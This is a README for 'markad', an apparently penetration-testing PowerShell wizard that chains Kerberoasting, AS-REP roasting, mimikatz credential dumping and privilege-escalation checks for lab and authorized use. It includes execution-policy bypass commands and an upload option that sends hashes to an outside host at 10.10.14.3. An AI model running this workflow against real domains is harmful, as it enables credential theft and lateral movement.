# markad

One-stop AD attack wizard. Runs [markroast](../markroast) (Kerberoasting +
AS-REP roasting), [markkatz](../markkatz) (LSASS/SAM/DPAPI via mimikatz), and
optionally [markpeas-win](../markpeas-win) (local privesc) as a single guided
walkthrough instead of you running each by hand and stitching the results
together yourself. It branches on what it actually finds — cracked
Kerberoast/AS-REP creds, or local admin for markkatz — and tells you the
exact next command either way, in plain English.

> Authorized security testing / OSCP / HTB lab use only.

---

## Quick start

```powershell
# Guided walkthrough, asks before each expensive step
powershell -ep bypass -f markad.ps1

# Fully automated: recon, roast, crack, dump creds if elevated -- no prompts
powershell -ep bypass -f markad.ps1 -Auto -Wordlist rockyou.txt

# hashcat isn't on the target -- have it print the exact upload command instead
powershell -ep bypass -f markad.ps1 -UploadUrl http://10.10.14.3:8000/upload

# Point at engines that aren't next to the scripts
powershell -ep bypass -f markad.ps1 -RubeusPath C:\Tools\Rubeus.exe -MimikatzPath C:\Tools\mimikatz\x64\mimikatz.exe

# Print the literal manual commands (Rubeus/hashcat/mimikatz) and run nothing
powershell -ep bypass -f markad.ps1 -Man
```

**Note:** PowerShell flags use a single dash (`-Man`), not double-dash
(`--man`) like Linux CLI tools — a double-dash flag is silently ignored
rather than erroring, which looks like it did nothing.

markad expects `markroast.ps1`, `markkatz.ps1`, and `markpeas-win.ps1` either
**next to this script** (drop all in the same folder on the target —
simplest for a real engagement) or at the sibling toolkit layout
`..\markroast\markroast.ps1` / `..\markkatz\markkatz.ps1` /
`..\markpeas-win\markpeas-win.ps1` (how this repo is laid out, for dev use).
Override with `-RoastScript` / `-KatzScript` / `-PeasScript`. markpeas-win is
optional — markad runs fully without it, just skips the auto-offer to run it.

## What it does

1. **Snapshot**: who you are, elevated or not, domain-joined or not.
2. **Step 1 — Kerberoasting + AS-REP roasting** (both work as any domain
   user, no admin needed):
   - Runs `-Scope stats` first — free recon, no tickets requested.
   - Asks (or, with `-Auto`, just proceeds) to request + crack tickets for
     every Kerberoastable account, via markroast's RC4/AES-aware hashcat
     export.
   - Separately asks (or auto-proceeds) to also try **AS-REP roasting** —
     a different attack surface (`DontRequirePreauth` accounts) that needs
     no valid credentials at all, so it's offered even if Kerberoasting
     found nothing.
   - If hashcat isn't on this box (the normal case for a Windows target),
     markroast prints the exact transfer command itself — pass `-UploadUrl`
     so that's a ready-to-paste `iwr -Method Put` line instead of a manual
     step you have to remember.
3. **Step 2 — Credential dumping** (needs local admin):
   - If elevated: runs markkatz across LSASS/SAM/DPAPI.
   - If **not** elevated: instead of dead air, it checks whether Step 1
     already cracked a password (from either roast type) and prints exactly
     how to test that account for local admin
     (`nxc smb ... -u <user> -p '<pass>'`) here or on other hosts. Either
     way, it then asks (or auto-proceeds) to run **markpeas-win.ps1** for
     ranked local privesc enumeration, if that script is available.
4. **Summary**: what got cracked (Kerberoast + AS-REP combined), what got
   dumped, a one-line verdict on whether you have anything usable yet, and —
   this is the part that used to require scrolling back up through the whole
   transcript — the exact `hashcat`/`iwr` command for every hash that's
   still uncracked, reprinted at the very end.

## `-Man` mode: manual commands, nothing executed

Pass `-Man` and markad prints the literal Rubeus/hashcat/mimikatz command
sequence an auto run would use — one block per step, copy-paste ready — and
exits without running or touching anything. Useful for:
- Typing each step yourself for OSCP-exam documentation or to learn the
  manual technique instead of relying on the wrapper.
- A machine where the wrapper can't run for some reason (execution policy,
  AV flagging the script content, etc.) but you still want the exact
  commands instead of re-deriving them from memory.

## Options

| Flag | Purpose |
|------|---------|
| `-Auto` | Non-interactive: proceed through every step without prompting |
| `-Man` | Print the manual command sequence only; run nothing |
| `-Wordlist <path>` | Passed through to markroast/markkatz for hash cracking, if hashcat is on this box |
| `-UploadUrl <url>` | Passed through to markroast/markkatz -- when hashcat isn't found locally (the common case), they print the exact `iwr -Method Put` command to send hashes to this URL instead of leaving you to work it out |
| `-RubeusPath` / `-MimikatzPath` | Passed through to markroast / markkatz |
| `-RoastScript` / `-KatzScript` / `-PeasScript` | Override where the three sub-tools live |
| `-OutDir <path>` | Where markad's own intermediate JSON files land (default: current directory) |
| `-NoColor` | Disable ANSI colour (passed through too) |

## Error handling

Every failure point — a sub-script missing, an engine binary not found, not
elevated, zero results — prints a plain-English reason and the exact next
command to run, rather than a bare error or silent nothing. If a sub-script
throws unexpectedly, markad catches it and tells you the direct command to
re-run standalone so you can see the full error.

## Why not just merge markroast and markkatz into one file?

They stay separate on purpose — they solve genuinely different problems
(Kerberoasting needs no privilege at all; LSASS/SAM/DPAPI dumping needs
local admin) and each is independently useful and testable on its own. markad
is the glue that chains them for the common case, but if you already know
which one you need, running it directly is still the fastest path.
